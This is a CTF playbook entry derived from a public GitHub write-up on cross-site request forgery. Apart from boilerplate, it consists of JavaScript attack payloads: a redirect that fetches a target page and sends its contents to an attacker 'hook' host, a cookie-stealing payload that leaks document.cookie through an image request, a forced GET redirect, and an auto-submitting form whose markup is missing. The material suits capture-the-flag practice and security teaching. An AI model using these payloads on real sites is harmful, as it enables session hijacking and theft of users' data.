# csrf

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-0A240091264D1FE7`
> Repository: ByamB4/Common-CTF-Challenges
> Original path: web/csrf/README.md
> Source: https://github.com/ByamB4/Common-CTF-Challenges/blob/fa3d3f5fd43e723c163ef2fe568c6c724091745f/web/csrf/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** Common CTF Challenges
**Difficulty:** 

## Description

Public common ctf challenges write-up for csrf.

## Concept

Public common ctf challenges write-up for csrf.

## Objective

Reproduce the documented solution for csrf and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Redirect + Send data
- GET
- POST
- Steal cookie

## Phases

### analysis: Redirect + Send data

Perform the documented Redirect + Send data step.

Documented artifact:

  
    
      const payload = encodeURIComponent(
        'fetch("http://host/target_endpoint")' +
          '.then(response => response.text())' +
          '.then(data => {' +
          '  fetch("http://hook/?flag=" + encodeURIComponent(data));' +
          '})'
      );
      window.location = 'http://host?msg=' + payload;

### analysis: GET

Perform the documented GET step.

Documented artifact:

    window.location = "http://host/publish";

### analysis: POST

Perform the documented POST step.

Documented artifact:

  
    Redirecting...
    
    
    
      document.getElementById("csrfForm").submit();

### analysis: Steal cookie

Perform the documented Steal cookie step.

Documented artifact:

  
    
      const payload = encodeURIComponent(
        'var i=new Image();i.src="http://hook/?c="+encodeURIComponent(document.cookie);'
      );
      window.location = 'http://target?msg=' + payload;

## Source

- Repository: `ByamB4/Common-CTF-Challenges`
- Path: `web/csrf/README.md`
- Commit: `fa3d3f5fd43e723c163ef2fe568c6c724091745f`
- URL: https://github.com/ByamB4/Common-CTF-Challenges/blob/fa3d3f5fd43e723c163ef2fe568c6c724091745f/web/csrf/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
